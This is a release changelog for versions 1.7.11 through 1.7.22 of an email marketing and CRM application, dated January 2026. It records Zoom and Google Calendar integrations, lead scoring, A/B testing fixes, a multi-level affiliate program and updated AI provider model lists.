- **Message Scheduling - Select Date Button:**
  - Fixed "Select date and time" prompt being unresponsive when clicked after switching tabs (e.g., A/B Testing).
  - Changed non-interactive `<span>` element to a clickable `<button>` that navigates to the Settings tab.
  - Added hover effects to clearly indicate the element is interactive.

- **Zoom Integration Scopes:**
  - Fixed "Invalid scope" error during authorization by updating OAuth scopes to the new granular format (e.g., `meeting:write:meeting:admin`).
  - Updated integration instructions in Marketplace to reflect the new strict granular permission requirements.
  - Added UI labels for new granular scopes in the "Granted Permissions" display.

- **A/B Test Confidence Threshold Validation:**
  - Fixed validation mismatch where backend blocked saving A/B tests with confidence threshold below 80%, even though the UI allowed values down to 60%.
  - Updated validation rules in `MessageController`, `AbTestController`, and `Api/V1/AbTestController` to accept minimum value of 60%.

## [1.7.22] – Short Description

**Release date:** 2026-01-27

### Added

- **Zoom Integration Enhancements:**
  - **Granted Permissions Display:** Added functionality to display actually granted permissions (scopes) in the Zoom settings after authorization.
  - **Connection Details:** Zoom connection information now includes a list of granted scopes with helpful descriptions (e.g., "Create Meetings").
  - **Database Migration:** Added `granted_scopes` column to `user_zoom_connections` table to store OAuth scopes.

- **Lead Scoring - Default Contact Created Rule:**
  - Added missing `contact_created` event to default scoring rules (+5 points).
  - New contacts now automatically receive initial score when created in CRM.

- **Message Campaign Tags:**
  - **Tag Selector:** Added ability to assign tags to messages directly in the message creator/editor (`Create.vue`).
  - **UI Integration:** New campaign tag selector in the "Settings" tab of the message wizard.
  - **Backend Sync:** Updated `MessageController` to handle validation and synchronization of `tag_ids`.
  - **Localization:** Added translations for campaign tags in PL, EN, DE, ES.

- **Campaign Statistics Translations:**
  - Complete translations for the new Campaign Statistics feature in Polish, English, German, and Spanish.

### Fixed

- **Lead Scoring - Queue Processing:**
  - Fixed `LeadScoringListener` using separate `scoring` queue that wasn't being processed by the default worker.
  - Changed to use `default` queue ensuring scoring events are processed correctly.

- **Lead Scoring - Timezone Handling:**
  - Fixed `checkDailyLimit()` in `LeadScoringService` using server timezone instead of contact owner's timezone.
  - Fixed `getAnalytics()` in `LeadScoringService` using server timezone for date calculations.
  - Fixed `getScoreTrend()` in `CrmContact` using server timezone for trend calculations.
  - All scoring date calculations now correctly use the user's configured timezone.

- **Production Error Fixes:**
  - Fixed `SyncPendingCalendarTasks` command failing with "Column not found: due_at". Corrected column name to `due_date`.
  - Fixed integrity constraint violations in email tracking (`email_clicks`, `email_opens`) by adding validation for deleted subscribers.
  - Fixed `SubscriberPreferencesController` error when rendering system pages for deleted subscribers (handled nullable subscriber).
  - Fixed Global Stats page (`/settings/stats`) crashing with "Allowed memory size exhausted" error by removing unnecessary eager loading of subscribers in `GlobalStatsController`.

### Changed

## [1.7.21] – Short Description

**Release date:** 2026-01-27

### Added

- **Google Calendar Synchronization:**
  - **Auto-Sync Safety Net:** Implemented a new background process (`calendar:sync-pending-tasks`) running every minute to automatically detect and fix tasks that failed to sync with Google Calendar during creation.
  - Ensures 100% reliability by acting as a "safety net" for tasks that have sync enabled but are missing their calendar event ID due to queue delays or errors.

- **CRM Task Modal Enhancements:**
  - **Auto-Select Contact:** Automatically pre-selects the current contact when creating a task from the Contact Profile (`Contacts/Show.vue`).
  - **Required Contact:** Made assigning a contact mandatory for all tasks, with frontend and backend validation to ensure data integrity.
  - **Integration Support:** Enabled Google Meet and Zoom integration toggles when creating tasks from the Contact Profile (previously only available in Tasks dashboard).
  - **Localization:** Added missing translations for validation messages and integration labels in PL, EN, DE, ES.

- **Task Type Color Customization:**
  - **Customizable Colors:** Added a new settings section in Google Calendar integration allowing users to define custom colors for each task type (Call, Email, Meeting, Task, Follow-up).
  - **Calendar Sync:** Updated Google Calendar synchronization to use these custom colors (mapped to the closest available Google color ID) for events.
  - **Frontend:** Added color pickers with presets and custom hex input support. These settings are stored in `user_calendar_connections`.
  - **Localization:** Added missing translations for task color settings in PL, EN, DE, ES.

### Fixed

### Changed

## [1.7.20] – Short Description

**Release date:** 2026-01-27

### Added

### Fixed

- **Zoom Integration Translations:**
  - Fixed missing translations for Zoom integration in Task Modal (`crm.task.zoom.add_email`, `add_guest`, `attendees_hint`) in PL and EN.
  - Added missing Zoom attendees translations for German and Spanish locales.

- **CRM Notification Classes:**
  - Fixed production errors in `crm:check-overdue-tasks` scheduled command caused by missing notification classes.
  - Created `TaskOverdueNotification.php` - sends email and database notification when a CRM task becomes overdue.
  - Created `DealStageChangedNotification.php` - notifies deal owner when a deal stage changes (especially for won/lost deals).
  - Created `ContactRepliedNotification.php` - notifies when a CRM contact responds through any communication channel.

- **Zoom Integration & Calendar Sync:**
  - Fixed critical `ArgumentCountError` in `SyncTaskToCalendar` job by correctly passing `UserZoomConnection` when creating meetings.
  - Fixed missing Zoom join link in Google Calendar events by adding it to the `location` field, enabling the native "Join" button.
  - **New:** Zoom meetings are now automatically deleted when a CRM task is deleted.
  - **New:** Zoom meetings are now automatically updated when task title or time changes.
  - **New:** Disabling "Zoom Meeting" toggle on an existing task now deletes the associated Zoom meeting.
  - Fixed duplicate Zoom meetings being created on job retry by refreshing task state from database before checking `zoom_meeting_id`.
  - Fixed `zoom_meeting_link` column truncation error by expanding from VARCHAR(500) to TEXT to accommodate long Zoom start URLs with JWT tokens.

### Changed

## [1.7.19] – Short Description

**Release date:** 2026-01-26

### Added

- **CRM Task Action Feedback:**
  - **Toast Notifications:** Added visual feedback (toast messages) for task actions: Reschedule (Tomorrow, +3 Days, +1 Week), Create Follow-up, and Delete.
  - **Delete Confirmation:** Replaced browser-native confirm dialog with a proper "Confirm Delete" modal for tasks.
  - **Instant Updates:** Task list now automatically refreshes after rescheduling or creating follow-ups to reflect changes in the current filter view immediately.

- **Subscriber Import Column Mapping:**
  - **Flexible Mapping:** Implemented a new interface allowing users to map CSV columns to system fields (Email, Name, Phone) and Custom Fields during import.
  - **Smart Detection:** Automatically detects and suggests column mappings based on header names and content analysis.
  - **Custom Field Support:** Values mapped to custom fields are automatically stored in the `fieldValues` relationship.
  - **Header Control:** Added "First row contains headers" toggle to handle files with or without headers.
  - **Localization:** Full translations for the mapping interface in EN, PL, DE, ES.

- **Zoom & Google Meet Integration Improvements:**
  - **New Guest Management for Zoom:** Implemented "Invited Guests" section for Zoom Meetings in Task Modal, matching Google Meet functionality.
  - **Auto-Add Contact:** Enabling Zoom integration now automatically adds the assigned contact's email to the attendee list.
  - **Smart Visibility:** Zoom and Google Meet sections are now always visible for meeting-type tasks.
  - **Connection State Handling:** Added "Connect to activate" overlay and disabled state for integration sections when the respective service is not connected.
  - **Localization:** Added translations for guest management and connection status messages in PL, EN, DE, ES.

### Fixed

- **CRM Task Rescheduling:**
  - Fixed an issue where rescheduling a task would reset its time to midnight (00:00). Now preserves the original time while changing the date.
  - Fixed task visibility issue where rescheduled tasks remained visible in the "Today" filter until manual refresh.

- **Anthropic AI Integration - Content Generation Timeout:**
  - Fixed Anthropic Claude not working when generating email content, templates, or A/B tests due to insufficient API timeout.
  - Added custom `makeRequest()` override in `AnthropicProvider.php` with 120s timeout (BaseProvider uses 30s which was too short for large prompts).
  - Improved error handling with proper Anthropic API error structure parsing (`error.message` and `error.type`).
  - Added detailed logging for API errors to help with debugging.
  - Fixed text fragment generation (`mode='text'`) using `max_tokens_small` (8000) instead of `max_tokens_large` (50000), causing incomplete responses for longer content.

- **Task Modal Stability:**
  - Fixed `TypeError` crash when opening task modal without an active Google Calendar connection.
  - Added safe access to calendar connection properties in the UI.

### Changed

- **Meeting Integration UX:**
  - **Visibility:** Google Meet and Zoom options are now visible for "Meeting" tasks even when disconnected (displayed as disabled with explanatory status message), improving feature discoverability.
  - **Status Messages:** Added clear status indicators distinguishing between "Configuration required" and "Enable sync first" states.
  - **Localization:** Added missing translation keys for integration status messages in PL and EN.

## [1.7.18] – Short Description

**Release date:** 2026-01-26

### Added

- **Subscriber Column Ordering:**
  - **Drag and Drop:** Added active/available column lists with drag-and-drop ordering for subscribers.
  - **Persistence:** Implemented local storage persistence for column order to maintain user preferences.
  - **Localization:** Updated translations for the new column settings labels in EN, PL, DE, ES.

- **Message Open Triggers:**
  - **New Trigger Types:** Added "Opened message" (`opened_message`) and "Did not open message" (`not_opened_message`) triggers.
  - **Targeting:** Allows sending follow-up messages based on whether a subscriber opened a specific previous message.
  - **Filtering Logic:** Implemented backend filtering in `Message::getUniqueRecipients` using `EmailOpen` data.
  - **UI Implementation:** Added message search and selection in the campaign wizard (`Create.vue`).
  - **Localization:** Full translations in EN and PL.

- **CRM Delete Functionality:**
  - **Company Deletion:** Implemented comprehensive delete flow for companies with `delete_contacts` option.
  - **Contact Deletion:** Added delete button and confirmation modal for contacts.
  - **Modals:** Added confirmation modals with detailed consequence information (e.g. unlinking vs deleting contacts).
  - **Backend:** Updated `CrmCompanyController::destroy` to handle optional contact deletion.
  - **UI/UX:** Added delete buttons to Show and Index pages for both Contacts and Companies.

- **Zoom Integration Enhancements:**
  - **Google Calendar Sync:** Zoom meeting links are now automatically added to the Google Calendar event description during synchronization.
  - **Guest Management:** Unified guest management for both Zoom and Google Meet. Guests added in CRM are correctly passed to Zoom meeting attendees.
  - **UX Improvements:** Improved "Add Guest" input with a dedicated "Add" button and better validation.
  - **Localization:** Added missing Zoom translations for all supported languages (PL, EN, DE, ES).

## [1.7.17] – Short Description

**Release date:** 2026-01-26

### Added

- **Subscription Forms - Status Toggle:**
  - **Quick Action:** Added a toggle button in the forms list (`Index.vue`) to quickly activate/deactivate forms without entering edit mode.
  - **Visual Feedback:** Status button changes icon and color (green checkmark for activation, orange power icon for deactivation).
  - **Backend Support:** Implemented `toggleStatus` endpoint in `SubscriptionFormController`.

- **CRM Task Duration Picker:**
  - Added duration picker with presets (5, 10, 15, 30, 60, 120 min) and "Custom" option to Task Modal.
  - Implemented automatic end time calculation based on selected duration and start time.
  - Implemented reverse detection of duration preset when end time is manually changed.
  - Added localization for duration controls in EN, PL, DE, ES.

- **Resubscription Autoresponder Reset:**
  - Added new per-list setting `reset_autoresponders_on_resubscription` (default: enabled).
  - When enabled, re-subscribing to a list deletes old queue entries and sends autoresponders from the beginning.
  - When disabled, existing queue entries are preserved (original behavior).
  - UI toggle added to list settings under "Subscription" tab.

### Improved

- **Subscription Forms UX:**
  - **Toast Notifications:** Added clear toast notifications for all form actions (save, duplicate, delete, status change) in both List and Builder views.
  - **Visual Feedback:** Improved success states in the Form Builder save button.
  - **Localization:** Added full translations for form status actions in PL and EN.

- **CRM Calendar - Weekly View Overlap Handling:**
  - Implemented advanced collision detection algorithm to handle overlapping events.
  - Events occurring at the same time are now displayed side-by-side (sharing column width) instead of stacking on top of each other.
  - Improved readability for busy schedules with concurrent tasks.

- **CRM Calendar - Daily View:**
  - Added new detailed "Day" view mode accessible via view toggle and by clicking day headers.
  - Features larger time slots (72px/hour) for better readability of event details.
  - Displays full event information including priority, contact name, and description.

### Fixed

- **Subscriber Restoration:**
  - Fixed an issue where re-adding a soft-deleted subscriber would retain old list memberships, original subscription date, and message queue history.
  - Implemented complete reset of subscriber state on restoration: detaches all previous lists, deletes all message queue entries (allowing fresh autoresponder sequences), and sets a fresh `subscribed_at` timestamp.

- **Autoresponder Queue Statistics:**
  - Fixed an issue where subscribers with pending queue entries (PLANNED/QUEUED) were incorrectly counted as "Missed" for Day 0 autoresponders.
  - Added a new `pending` statistic to `getQueueScheduleStats` to accurately track subscribers waiting for CRON processing.

- **SendEmailJob Argument Validation:**
  - Fixed critical `TypeError` exceptions in `FunnelExecutionService`, `FunnelRetryService`, and `AutomationActionExecutor` where `SendEmailJob` was instantiated with incorrect argument types (string or array instead of `Mailbox` model).
  - Ensured email sending reliability in Funnels and Automations.

- **CRM Tasks Timezone Handling:**
  - Fixed an issue where CRM tasks were parsed in UTC instead of the user's timezone, causing a 1-hour offset when syncing to Google Calendar (e.g., Warsaw time).
  - Updated `GoogleCalendarService` to correctly convert UTC stored dates to the user's specific timezone before sending to Google Calendar API.
  - Fixed `CalendarGrid.vue` to compare dates using the local timezone instead of UTC, ensuring events appear on the correct days regardless of user's location.
  - Added `userTimezone` prop to Dashboard and Task views to ensure consistent date presentation across the frontend.

- **Google Calendar Synchronization:**
  - Fixed `destroy` action not removing the event from Google Calendar before deleting the task locally.
  - Fixed `update` action not synchronizing changes when the task was already connected to Google Calendar.
  - Fixed `reschedule` action not updating the event date in Google Calendar.
  - Added consistent JSON responses for `destroy`, `reschedule` and other task actions.

## [1.7.16] – Short Description

**Release date:** 2026-01-26

### Added

- **Zoom Integration for CRM Tasks:**
  - **Full Video Meeting Support:** Parallel implementation to Google Meet, allowing users to choose between Zoom and Meet for CRM tasks.
  - **OAuth 2.0 Integration:** Secure connection via Zoom App Marketplace with token management (access/refresh tokens).
  - **Meeting Management:**
    - Automatic meeting creation when "Add Zoom Meeting" toggle is enabled in Task Modal.
    - Generates unique Join URL, Start URL, and Password for each task.
    - Stores meeting details (`zoom_meeting_id`, `zoom_join_url`, `zoom_start_url`, `zoom_password`) in `crm_tasks` table.
  - **UI Integration:**
    - Dedicated Marketplace page (`/marketplace/zoom`) with setup instructions.
    - Settings page (`/settings/zoom`) for managing OAuth credentials and connection status.
    - Seamless integration in Task Modal with automatic Google Meet mutual exclusivity (toggling one disables the other).
  - **Backend Architecture:**
    - `UserZoomConnection` model for secure credential storage.
    - `ZoomOAuthService` for handling authorization flow and token refresh.
    - `ZoomMeetingService` for API interactions.
    - Integration with `SyncTaskToCalendar` job to ensuring meetings are created during calendar sync.
  - **Localization:** Full translations in EN, PL, DE, ES.

- **CRM Sales Funnel Improvements:**
  - **Deal Detail Modal:** Added a modal to view and edit deal details (name, value, stage, contact, company) directly from the Kanban board by clicking on a deal.
  - **Searchable Selects:** Implemented `SearchableSelect` component for Contacts and Companies in the deal form, enabling real-time search for large datasets.
  - **Smart Form Association:**
    - Automatically loads the associated Company when a Contact is selected.
    - Filters the Contact list to show only relevant employees when a Company is selected first.
  - **Delete Confirmation:** Added a safety confirmation modal when deleting a deal from the Kanban board.
  - **Backend Endpoints:** Added `/crm/contacts/search` and `/crm/companies/search` endpoints to support frontend search components.

- **Google Meet Integration for CRM Tasks:**
  - Automatic Google Meet link creation when syncing meeting-type tasks to Google Calendar.
  - Toggle "Add Google Meet link" in Task Modal (visible for meeting tasks with calendar sync enabled).
  - Guest invitation system: add attendee emails to calendar events with automatic email invitations.
  - Auto-add CRM contact email to attendees when Meet is enabled.
  - Guest response status tracking: syncs attendee status (accepted, declined, tentative) from Google Calendar.
  - Status icons displayed next to attendee emails in Task Modal.
  - New database columns: `google_meet_link`, `google_meet_id`, `include_google_meet`, `attendee_emails`, `attendees_data`.
  - Added dedicated Marketplace page (`/marketplace/google-meet`) with features, setup guide, and quick actions.
  - Full translations in PL, EN, DE, ES including guest status labels.

- **CRM Tasks - Calendar View Improvements:**
  - Default view changed from Monthly to Weekly for better task visibility.
  - Calendar automatically scrolls to 8:00 AM on load instead of midnight.
  - Clicking task filters (Overdue, Today, Upcoming, Completed) now automatically switches to List view.

- **Google Calendar Events in List View:**
  - Events from Google Calendar are now displayed in a dedicated section below tasks in List view.
  - Events are visually marked with blue Google Calendar icon and "📅 Google" badge.
  - Location information displayed for events that have it.
  - Fetches events for the next 7 days when switching to List view.

- **Google Meet Quick Join:**
  - Added "Meet" button to each task in List view that has a Google Meet link.
  - Added "Join Meet" button to Google Calendar events that have Google Meet links.
  - All Meet buttons open in a new browser tab for seamless joining.

- **Meeting Reminder Notifications:**
  - Real-time notification system for upcoming meetings with Google Meet links.
  - 5-minute warning: dismissible orange notification with "Prepare to join" button.
  - 1-minute / Now alert: sticky red notification that cannot be dismissed, with prominent "Join Meeting" button.
  - Two-tone audio notification using Web Audio API (no external files needed).
  - Checks for upcoming meetings every 30 seconds.
  - Works with both CRM tasks and Google Calendar events.
  - New API endpoint `/crm/tasks/upcoming-meetings`.
  - New composable `useMeetingReminders.js` and component `MeetingReminderNotification.vue`.

### Fixed

- **Database Migration Compatibility:**
  - Fixed migration `2026_01_25_200000_add_is_default_to_crm_follow_up_sequences` failing on Laravel 11 with error "Method getDoctrineSchemaManager does not exist".
  - Replaced deprecated Doctrine DBAL usage with native MySQL `SHOW INDEX` query for index existence checking.

- **Autoresponder List Selection:**
  - Unified the audience selection interface for autoresponder messages to match the broadcast message experience.
  - Replaced the simple list dropdown with the advanced group/tag-based selection component.
  - Added support for "Excluded Lists" in autoresponder messages, allowing users to prevent sending to specific list subscribers.

## [1.7.15] – Short Description

**Release date:** 2026-01-25

### Improved

- **Docker Container Startup:**
  - Enhanced `docker-entrypoint.sh` to prevent `500 Server Error` caused by missing database migrations.
  - Added pre-flight check to display pending migrations count.
  - Implemented automatic retry mechanism (3 attempts with 5s delay) for migration execution.
  - Added post-execution verification to ensure database schema is fully up to date before starting the application.

### Fixed

- **Scheduled Command Typo:**
  - Fixed `cron:notify-overdue-tasks` command not found error by correcting the scheduled command name to `crm:check-overdue-tasks` in `console.php`.

### Added

- **CRM Navigation & Lead Scoring:**
  - Added navigation links for "Lead Scoring" (`/crm/scoring`) and "Sequences" (`/crm/sequences`) to the CRM sidebar menu.
  - Implemented auto-seeding of default scoring rules when a user visits the scoring settings page for the first time.
  - Added confirmation modals for "Reset to Defaults" and "Delete Rule" actions in the Lead Scoring configuration page (`ScoringRules.vue`).

- **CRM Contact Search:**
  - Added real-time subscriber search in CRM Contact creation form with autocomplete dropdown.
  - Implemented intelligent matching by email, name, or phone number with debounce optimization.
  - Added auto-filling of contact forms when an existing subscriber is selected.
  - New internal endpoint `/crm/contacts/search-subscribers` for secure searching.
  - Full translations in PL, EN, DE, ES.

- **CRM Task Time Picker:**
  - Added start and end time selection fields to task creation and edit forms (default 09:00–10:00).
  - Updated Google Calendar synchronization to use task's actual end time instead of default +1 hour.
  - Updated Google Calendar synchronization to respect the user's configured timezone instead of the application default.
  - Fixed dark mode styling for time picker icons (black icons on black background).
  - Added `due_time` and `end_time` translations in PL, EN, DE, ES.

- **CRM Default Follow-up Sequences:**
  - **4 Professional Templates:** Implemented 4 highly effective default follow-up sequences ("New Lead Nurturing", "Contact Recovery", "After Meeting Follow-up", "Sales Closing") created automatically for new users.
  - **Restore Functionality:** Added "Restore Defaults" option in the Sequences dashboard with a safety confirmation modal to reset sequences to their original state.
  - **Dynamic Localization:** Implemented smart model-based translation for sequence names/descriptions, ensuring they display in the user's selected language (PL/EN) regardless of database content.
  - **UI Indicators:** Added "Default" and "Custom" badges to easily distinguish between system templates and user-modified sequences.
  - **Backend:** New `DefaultFollowUpSequencesService` and `restoreDefaults` endpoint structure.

- **CRM Tasks - Calendar View:**
  - Added new "Calendar" tab to Tasks dashboard with Month and Week views.
  - Implemented interactive calendar interface (`CalendarGrid.vue`) with date navigation.
  - Added visual indicators for task priorities, completion status, and Google Calendar events.
  - Integrated task management: clicking calendar events opens the task edit/create modal.
  - Backend: Added `/crm/tasks/calendar-events` endpoint for efficient date-range querying.
  - Localization: Full translations in PL and EN.

### Fixed

- **Lead Scoring UI:**
  - Fixed "Reset to Defaults" button not working by replacing the native browser `confirm()` dialog (which was blocked or ignored) with a custom modal component.
  - Fixed missing default rules for new users by adding an auto-seed check in `LeadScoringController`.

## [1.7.14] – Short Description

**Release date:** 2026-01-25

### Added

- **CRM Dashboard - Follow-up Widget:**
  - Added "Follow-ups" widget to the CRM Dashboard showing the number of active sequences.
  - Widget links directly to the sequences list (`/crm/sequences`).

- **CRM Follow-up System - Enhancements:**
  - **Email/SMS Reminders:** Implemented `TaskReminderMail` and extended `crm:send-task-reminders` command to send email notifications based on user preferences.
  - **Automated Triggers:** Created `FollowUpSequenceListener` to automatically enroll contacts in sequences based on CRM events: `on_deal_created`, `on_contact_created`, `on_task_completed`, `on_deal_stage_changed`.
  - **Effectiveness Reporting:** Added comprehensive reporting pages for sequences (`/crm/sequences/{id}/report`) with funnel charts, conversion rates, and activity stats.
  - **UI Integration:** Added "Report" button to sequence cards in the list view for quick access to statistics.

### Added

- **Google Calendar Integration:**
  - **Two-Way Sync:** Implemented professional two-way synchronization between CRM tasks and Google Calendar events.
  - **OAuth 2.0 Connection:** Full OAuth flow using existing Google Integrations for calendar access.
  - **Push Notifications:** Real-time event change detection via Google Calendar push notifications (webhooks).
  - **Task-to-Event:** CRM tasks with `sync_to_calendar` enabled automatically create/update Calendar events.
  - **Event-to-Task:** Changes made in Google Calendar are reflected back in CRM tasks.
  - **Database:** New `user_calendar_connections` table and sync fields on `crm_tasks`.
  - **Services:** `GoogleCalendarService` for Calendar API operations, `GoogleCalendarOAuthService` for token management.
  - **Jobs:** `SyncTaskToCalendar` for async sync, `ProcessCalendarWebhook` for handling push notifications.
  - **Console Command:** `calendar:refresh-channels` for maintaining webhook channels.
  - **UI:** Calendar settings page (`Settings/Calendar/Index.vue`) with connection management.
  - **Navigation:** Integrated Calendar settings into the main Sidebar menu under Settings group.
  - **Testing:** Added feature tests covering connection flow and sync logic (`GoogleCalendarIntegrationTest`).
  - **Localization:** Full translations in EN and PL.
  - **Recurring Tasks:** Implemented support for recurring tasks (Daily, Weekly, Monthly, Yearly) with RRULE compatibility for Google Calendar.
  - **Conflict Resolution:** Added conflict detection strategies with a dedicated UI for resolving data mismatches between CRM and Google Calendar.
  - **Bulk Sync:** Added "Sync All Tasks" functionality to the Calendar Settings page to process all pending syncs in batches.
  - **Task UI Enhancements:** Added direct "Sync to Calendar" toggle and calendar selection dropdown in the Task Modal.

- **CRM Follow-up System:**
  - **Sequences:** Implemented comprehensive Follow-up Sequence system allowing automated task creation and contact nurturing.
  - **Visual Builder:** Created `Sequences/Builder.vue` with drag-and-drop support for organizing sequence steps.
  - **Step Configuration:** Support for various action types (Task, Email, SMS, Wait) with configurable delays (days/hours).
  - **Contact Enrollment:** Added ability to enroll contacts into sequences directly from their profile or via automation.
  - **Database:** New tables: `crm_follow_up_sequences`, `crm_follow_up_steps`, `crm_follow_up_enrollments`.

- **CRM Task Enhancements:**
  - **Full Editing:** Tasks are now fully editable via a new modal interface (Title, Description, Type, Priority, Due Date).
  - **Quick Actions:** Added dropdown menu to task list with "Reschedule" (Tomorrow, +3 Days, +1 Week), "Create Follow-up", and "Snooze" actions.
  - **Snooze & Reminders:** Implemented "Snooze" functionality for task reminders and added visual indicators (badges) for task categories.
  - **Categorization:** Added visual badges for special task types: "Follow-up", "Reminder", "Important".
  - **Backend:** Enhanced `CrmTask` model with reminder support and parent/child relationship tracking.

- **Scheduled Commands:**
  - `crm:process-follow-ups`: Processes active sequence enrollments and creates tasks/actions every 5 minutes.
  - `crm:send-task-reminders`: Checks for due task reminders and sends notifications every 5 minutes.

### Fixed

- **A/B Test Tracking:**
  - Fixed an issue where email opens and clicks in A/B tests were not attributing to specific variants, causing 0% stats for all variants.
  - Added `ab_test_variant_id` to `$fillable` array in `EmailOpen` and `EmailClick` models to allow mass assignment.

### Changed

- **Task List UI:**
  - Improved `Tasks/Index.vue` with responsive grid layout, better filtering, and action menus.
  - Added direct link to "Sequences" management from the tasks dashboard.

## [1.7.13] – Short Description

**Release date:** 2026-01-23

### Added

- **Partner Program Expansion - Referral Tools:**
  - Added "Your Referral Tools" card to Partner Dashboard showing personalized referral link and code with copy-to-clipboard functionality.
  - Implemented referee tracking: new `referred_by_affiliate_id` column on `users` table to track which partner referred a user at registration.
  - Added referral detection for user registration via URL parameter (`?ref=CODE`) or cookie (`ns_affiliate`).
  - Created `/ref/{code}` route for seamless affiliate link tracking that redirects to registration with referral code.
  - Registration through referral now records a "lead" conversion for commission tracking.

- **Partner Registration Referrals (MLM Structure):**
  - Partner registration form now accepts optional referral code from existing partners.
  - Added referral banner showing "Referred by [Partner Name]" when registering via a referral link.
  - Enables multi-level tracking of partner-to-partner referrals.

- **Admin Partner Portal Access:**
  - Added "View as Partner" button to Affiliate Program dashboard header and Programs list.
  - Allows administrators to instantly access the Partner Portal for any affiliate program.
  - Automatically creates an affiliate account for the admin if one doesn't exist.

- **Partner Team Page ("My Team"):**
  - New `/partner/team` page displaying hierarchical view of partner's referral network.
  - Shows direct referrals (level 1) and their sub-referrals (level 2) with individual stats.
  - Team statistics: total partners, direct partners, team clicks, conversions, and earnings.
  - "Invite Partners" section with copy-to-clipboard referral link.
  - Added "My Team" to Partner Portal sidebar navigation.

- **Partner Program Translations:**
  - Full translations for all new partner features in PL, EN, DE, ES.
  - Updated both backend (PHP) and frontend (JSON) translation files.
  - New keys: referral tools, team page elements, referred by banners, view as partner.

### Fixed

- **Persistent Locale Selection:**
  - Implemented persistent locale storage using cookies to fix the issue where the browser's language setting overrides the user's manual selection after session expiration.
  - Updated `SetLocale` middleware to prioritize the `locale` cookie over the `Accept-Language` header.
  - Updated `LocaleController` to store the user's language preference in a cookie (valid for 1 year) upon manual selection.

- **A/B Testing - Sample Percentage & Sending Logic:**
  - Fixed critical issue where A/B tests were sending to all recipients immediately instead of respecting the configured `sample_percentage`.
  - Updated `processQueue` to properly limit sending to the sample size and auto-assign variants to recipients.
  - Implemented logic to automatically substitute message subject and preheader with the assigned variant's content during sending.
  - Added `ab_test_variant_id` to `MessageQueueEntry` model to track variant assignment per recipient.

- **Message Statistics UI:**
  - Fixed layout issue in "Recent Clicks" table where rows were stretched vertically due to grid alignment. Added `items-start` class to ensure independent height for "Recent Opens" and "Recent Clicks" cards.

### Changed

- **A/B Test UI Improvements:**
  - The "A/B Test" badge on the message list is now clickable and links directly to the results page.
  - Lowered the minimum confidence threshold for auto-winner selection from 80% to 60% to provide more flexibility.

## [1.7.12] – Short Description

**Release date:** 2026-01-23

### Fixed

- **Message Link Tracking:**
  - Fixed an issue where subscribe/unsubscribe list actions on tracked links were not working due to URL hash mismatches.
  - Updated `MessageTrackedLink` model to decode HTML entities in URLs during normalization, ensuring hashes match between HTML content and click events.
  - Updated `TrackedLinksSection.vue` to decode HTML entities when extracting links from message content for consistent tracking configuration.

- **Resend to Failed Subscribers:**
  - Fixed 419 Page Expired (CSRF) error when using "Resend to Failed" button by migrating from manual `fetch()` to Inertia `router.post()`.
  - Updated `MessageController` to return proper Redirect responses with flash messages instead of JSON, ensuring compatibility with Inertia.
  - Added missing translation keys for success/error messages in `src/lang/en/messages.php` and `src/lang/pl/messages.php`.

- **Anthropic AI Integration - Connection Test & Model Updates:**
  - Fixed Anthropic connection test failing with 404/401 errors due to outdated model IDs.
  - Updated `AnthropicProvider.php` to use the user-selected model for connection tests instead of forcing a hardcoded default.
  - Added detailed error logging with API key prefix and model information for easier debugging.
  - Improved error messages to distinguish between invalid API key (401) and model not found (404) errors.

### Changed

- **AI Provider Models Updated to January 2026:**
  - **Anthropic:** Updated to Claude 4.5 family (official January 2026 models):
    - `claude-sonnet-4-5-20250929` - Claude Sonnet 4.5 (recommended default)
    - `claude-haiku-4-5-20251001` - Claude Haiku 4.5 (fastest)
    - `claude-opus-4-5-20251101` - Claude Opus 4.5 (premium)
    - Added aliases (`claude-sonnet-4-5`, `claude-haiku-4-5`, `claude-opus-4-5`) for testing convenience.
    - Added older active snapshots: `claude-sonnet-4-20250514`, `claude-opus-4-20250514`, `claude-opus-4-1-20250805`.
    - Marked legacy Claude 3 models as deprecated with retirement dates.
  - **OpenAI (OpenRouter):** Updated to GPT-5.2 Preview, GPT-5 Pro, o3 reasoning models.
  - **Google Gemini:** Updated default to `gemini-2.5-pro`.
  - **xAI Grok:** Updated default to `grok-3-ultra`.
  - **Ollama:** Updated to support Llama 4.1, Mistral 4, Phi-5, Qwen 3.

- **AI Integration Frontend:**
  - Updated `Index.vue` (AI Integrations settings page) with January 2026 model lists for all providers.
  - Updated `localizeModelName()` function to handle new date labels ("Styczeń 2026", "Nowość").
  - Added new translation keys `ai.models.january_2026` and `ai.models.new` in `pl.json` and `en.json`.

## [1.7.11] – Short Description

**Release date:** 2026-01-21

### Added

- **Partner Program Registration Flow:**
  - Fixed partner registration form not submitting due to field name mismatch (`agree_terms` vs `accept_terms`).
  - Added `website` field support to partner registration (validation, saving, database migration).
  - Created `Pending.vue` page shown after registration when manual approval is required.
  - Created 5 new authorization policies for affiliate system: `AffiliatePolicy`, `AffiliateProgramPolicy`, `AffiliateOfferPolicy`, `AffiliateCommissionPolicy`, `AffiliatePayoutPolicy`.

- **Partner Program Management UI:**
  - Added delete confirmation modal with program details (affiliates count, offers count).
  - Added full registration link display with copy-to-clipboard button and open-in-new-tab button.
  - Added visual feedback (checkmark icon) when link is copied successfully.
  - Full translations in EN, PL, DE, ES.

- **Multi-Level Affiliate Program Configuration:**
  - **Level Rules Editor:** New `LevelRulesEditor.vue` component for configuring commission percentages per tier (e.g., L1: 20%, L2: 5%, L3: 2%).
  - **MLM Toggle:** Added advanced settings panel to program Create/Edit forms with option to enable multi-level commissions.
  - **Attribution Model:** Configurable attribution model selection (First Click, Last Click, Linear) for determining which affiliate receives credit.
  - **Commission Hold Period:** Added configurable hold period (days) before commission auto-approval for refund protection.
  - **Backend Updates:** Extended `AffiliateController` to handle level rules, attribution model, and commission hold days.
  - **Database:** Added `commission_hold_days` column to `affiliate_programs` table.
  - **Full Translations:** Added 30+ new translation keys in EN, PL, DE, ES for all MLM-related settings.

- **Scheduling Validation:**
  - **Past Date Prevention:** Implemented validation in Email and SMS campaign creation to prevent users from selecting dates in the past.
  - **Smart Reset:** Automatically resets invalid dates to the minimum allowed time (Current Time + 5 minutes).
  - **Local Timezone Support:** Fixed timezone issues in date pickers to correctly respect the user's local time instead of UTC.
  - **Component Update:** Updated `TextInput` component to correctly inherit attributes like `min` and `max`.

### Fixed

- **Docker Installation - `.env` Folder Bug:**
  - Added explicit warning in `docker-compose.yml` header that `.env` file must be created BEFORE running `docker compose up -d`.
  - Added troubleshooting section in `DOCKER_INSTALL.md` explaining the issue and solution.
  - **Root Cause:** Docker creates a folder instead of a file when bind-mounting a non-existent source path.

